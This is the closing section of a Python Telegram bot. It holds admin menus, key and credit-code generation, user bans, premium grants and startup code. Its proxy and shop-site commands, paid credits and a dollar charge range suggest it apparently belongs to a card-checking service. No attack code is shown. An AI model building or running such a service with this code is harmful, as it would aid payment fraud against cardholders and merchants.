        f"🛡 <b><i>Proxy —</i></b> <code>/addproxy</code> | <code>/setproxy</code> | <code>/chkproxy</code> | <code>/delproxies</code>\n"
        f"🛒 <b><i>Sites —</i></b> <code>/addsite</code> | <code>/setsite</code> | <code>/chksite</code> | <code>/delsites</code>\n"
        f"{DIVIDER}\n{_footer_html()}"
    )
    buttons = [[Button.inline("« Back", b"adm_home")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"adm_keys"))
async def cb_adm_keys(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    text = (
        f"🔑 <b><i>KEYS &amp; CODES</i></b>\n{DIVIDER}\n"
        f"• <code>/genkey [days] [credits] [count]</code>\n• <code>/g_code [credits] [count]</code>\n"
        f"{DIVIDER}\n{_footer_html()}"
    )
    buttons = [[Button.inline("« Back", b"adm_home")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"adm_users"))
async def cb_adm_users(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    text = (
        f"👤 <b><i>USER CONTROL</i></b>\n{DIVIDER}\n"
        f"• <code>/users</code> | <code>/ban [uid]</code> | <code>/unban [uid]</code>\n"
        f"• <code>/addadmin [uid]</code> | <code>/broadcast [msg]</code>\n"
        f"{DIVIDER}\n{_footer_html()}"
    )
    buttons = [[Button.inline("« Back", b"adm_home")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.CallbackQuery(data=b"adm_plans"))
async def cb_adm_plans(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    text = (
        f"💎 <b><i>PLANS &amp; CREDITS</i></b>\n{DIVIDER}\n"
        f"• <code>/addpr [uid] [days]</code> | <code>/revoke [uid]</code> | <code>/addcr [uid] [amt]</code>\n"
        f"{DIVIDER}\n{_footer_html()}"
    )
    buttons = [[Button.inline("« Back", b"adm_home")]]
    await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer()


@client.on(events.NewMessage(pattern=r"(?i)^[/.]genkey\b"))
async def genkey_handler(event):
    if not is_admin(event.sender_id):
        return
    parts = event.raw_text.split()
    if len(parts) < 4 or not (parts[1].isdigit() and parts[2].isdigit() and parts[3].isdigit()):
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/genkey [days] [credits] [count]</code>", parse_mode="html")
    days, credits, count = int(parts[1]), int(parts[2]), min(int(parts[3]), 50)
    entries, key_lines = [], []
    for _ in range(count):
        key_str = f"HUNTER-{days}D-{credits}C-{uuid.uuid4().hex[:8].upper()}"
        entries.append({"key": key_str, "days": days, "credits": credits})
        key_lines.append(f"• <code>{key_str}</code>")
    await save_generated_keys(entries)
    await event.reply(
        f"🔑 <b><i>KEYS GENERATED ({len(entries)})</i></b>\n<code>{days}d</code> | <code>{credits} Cr</code>\n{DIVIDER}\n" + "\n".join(key_lines) + f"\n{DIVIDER}\n{_footer_html()}",
        parse_mode="html",
        link_preview=False
    )


@client.on(events.NewMessage(pattern=r"(?i)^[/.]g_code\b"))
async def g_code_handler(event):
    if not is_admin(event.sender_id):
        return
    parts = event.raw_text.split()
    if len(parts) < 3 or not parts[1].isdigit() or not parts[2].isdigit():
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/g_code 100 1</code>", parse_mode="html")
    credits, count = int(parts[1]), min(int(parts[2]), 50)
    codes = await generate_credit_codes(credits, count)
    code_lines = "\n".join(f"• <code>{c}</code>" for c in codes)
    await event.reply(f"🎟 <b><i>CODES ({credits} Cr each)</i></b>\n{DIVIDER}\n{code_lines}", parse_mode="html")


USERS_PER_PAGE = 10


def _render_users_page(users: list, page: int):
    total_pages = max(1, (len(users) + USERS_PER_PAGE - 1) // USERS_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    chunk = users[page * USERS_PER_PAGE:(page + 1) * USERS_PER_PAGE]
    lines = [f"<b>Users</b> · <code>{len(users)}</code> · Page <code>{page + 1}/{total_pages}</code>", DIVIDER]
    for u in chunk:
        uid = u["user_id"]
        uname = html.escape(u["name"] or "User")
        prem = "Premium" if (u["plan"] in ("Premium", "Owner") or is_admin(uid)) else "Trial"
        ban_tag = " · <code>BANNED</code>" if u["banned"] else ""
        lines.append(f"<a href='tg://user?id={uid}'>{uname}</a> <code>{uid}</code> · <code>{prem}</code> · <code>{u['credits']} cr</code>{ban_tag}")
    nav = []
    if page > 0:
        nav.append(Button.inline("« Prev", f"users_pg:{page - 1}".encode()))
    if page < total_pages - 1:
        nav.append(Button.inline("Next »", f"users_pg:{page + 1}".encode()))
    return "\n".join(lines), ([nav] if nav else None)


@client.on(events.NewMessage(pattern=r"(?i)^[/.]users$"))
async def users_list_handler(event):
    if not is_admin(event.sender_id):
        return
    users = await get_all_users()
    if not users:
        return await event.reply(f"<b><i>No users found.</i></b>", parse_mode="html")
    text, buttons = _render_users_page(users, 0)
    await event.reply(text, buttons=buttons, parse_mode="html")


@client.on(events.CallbackQuery(pattern=rb"^users_pg:(\d+)$"))
async def cb_users_page(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    page = int(event.pattern_match.group(1).decode())
    users = await get_all_users()
    text, buttons = _render_users_page(users, page)
    await safe_edit(event, text, buttons=buttons, parse_mode="html", fallback_chat_id=event.chat_id)
    await event.answer()


async def _resolve_target_uid(event, arg_idx: int = 1) -> int | None:
    parts = event.raw_text.split()
    if len(parts) > arg_idx and parts[arg_idx].lstrip("-").isdigit():
        return int(parts[arg_idx])
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.sender_id:
            return int(rm.sender_id)
    return None


@client.on(events.NewMessage(pattern=r"(?i)^[/.]ban\b"))
async def ban_handler(event):
    if not is_admin(event.sender_id):
        return
    target = await _resolve_target_uid(event, 1)
    if not target:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/ban [user_id]</code>", parse_mode="html")
    await set_banned(target, 1)
    await event.reply(f"🚫 <b><i>Banned —</i></b> <code>{target}</code>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]unban\b"))
async def unban_handler(event):
    if not is_admin(event.sender_id):
        return
    target = await _resolve_target_uid(event, 1)
    if not target:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/unban [user_id]</code>", parse_mode="html")
    await set_banned(target, 0)
    await event.reply(f"✅ <b><i>Unbanned —</i></b> <code>{target}</code>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]addpr\b"))
async def addpr_handler(event):
    if not is_admin(event.sender_id):
        return
    parts = event.raw_text.split()
    target, days = None, None
    if len(parts) == 2 and parts[1].isdigit() and event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.sender_id:
            target, days = int(rm.sender_id), int(parts[1])
    elif len(parts) >= 3 and parts[1].isdigit() and parts[2].isdigit():
        target, days = int(parts[1]), int(parts[2])
    if not target or not days:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/addpr [user_id] 30</code>", parse_mode="html")
    exp = await add_premium(target, days)
    await event.reply(f"💎 <b><i>Premium Granted</i></b>\n<code>{target}</code> | <code>{days}d</code> | <code>{exp} UTC</code>", parse_mode="html")
    try:
        await client.send_message(target, f"🎉 <b><i>{days} Days Premium activated on {html.escape(BOT_NAME)}!</i></b>", parse_mode="html")
    except Exception:
        pass


@client.on(events.NewMessage(pattern=r"(?i)^[/.]revoke\b"))
async def revoke_handler(event):
    if not is_admin(event.sender_id):
        return
    target = await _resolve_target_uid(event, 1)
    if not target:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/revoke [user_id]</code>", parse_mode="html")
    await revoke_premium(target)
    await event.reply(f"🔻 <b><i>Premium Revoked —</i></b> <code>{target}</code>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]addcr\b"))
async def addcr_handler(event):
    if not is_admin(event.sender_id):
        return
    parts = event.raw_text.split()
    if len(parts) < 3 or not parts[1].isdigit() or not parts[2].isdigit():
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/addcr [user_id] [amount]</code>", parse_mode="html")
    target, amount = int(parts[1]), int(parts[2])
    await add_credits(target, amount)
    u = await get_user(target) or {"credits": 0}
    await event.reply(f"💰 <b><i>Credits Added</i></b>\n<code>{target}</code> | <code>+{amount}</code> | <b><i>Balance:</i></b> <code>{u.get('credits', 0)} Cr</code>", parse_mode="html")
    try:
        await client.send_message(target, f"💰 <b><i>+{amount} Credits credited to your {html.escape(BOT_NAME)} account!</i></b>", parse_mode="html")
    except Exception:
        pass


# ====================== BOOT ======================
async def main():
    await init_db()
    print(f"[{BOT_NAME}] Starting bot ({SHARED_WORKERS}x workers, ${LOW_AMOUNT_MIN:.0f}-${LOW_AMOUNT_MAX:.0f})...")
    await client.start(bot_token=BOT_TOKEN)
    print(f"[{BOT_NAME}] Online! Bot By: {BRAND_TAG}")
    print(f"[{BOT_NAME}] Status: {get_current_api_url()}")
    await client.run_until_disconnected()


if __name__ == "__main__":
    asyncio.run(main())